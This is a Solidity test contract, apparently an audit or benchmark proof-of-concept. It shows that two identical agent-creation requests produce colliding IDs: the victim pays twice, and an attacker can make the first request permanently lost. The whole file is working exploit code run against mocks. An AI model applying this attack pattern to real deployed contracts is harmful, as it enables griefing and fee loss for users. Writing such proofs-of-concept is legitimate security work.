// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L13_r1 is ExhibitHarness {
    address constant USER = address(0xB0B);
    address constant ATTACKER = address(0xA77);
    uint256 constant COST = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid, string memory prop, string memory url)
        private
        returns (bytes32)
    {
        vm.prank(USER);
        return blueprint.createAgentWithToken(pid, prop, address(0), url, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("collision-project");
        string memory prop = "base64Proposal";
        string memory url1 = "server1";
        string memory url2 = "server2";

        bytes32 req1 = _createRequest(pid, prop, url1);

        bytes32 req2;
        bool secondOk;
        vm.prank(USER);
        try blueprint.createAgentWithToken(pid, prop, address(0), url2, address(mockToken)) returns (bytes32 r) {
            req2 = r;
            secondOk = true;
        } catch {
            secondOk = false;
        }
        assertTrue(secondOk, "second colliding request reverted");
        assertEq(mockToken.balanceOf(USER), 1000e18 - 2 * COST, "fees not paid twice");

        // Submit the second request first.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid, req2);

        // The first request should now be permanently lost.
        bool firstOk;
        vm.prank(ATTACKER);
        try blueprint.submitDeploymentRequest(pid, req1) returns (bool) {
            firstOk = true;
        } catch {
            firstOk = false;
        }
        assertFalse(firstOk, "first request was not lost");
        assertEq(req1, req2, "request ids did not collide");
    }
}
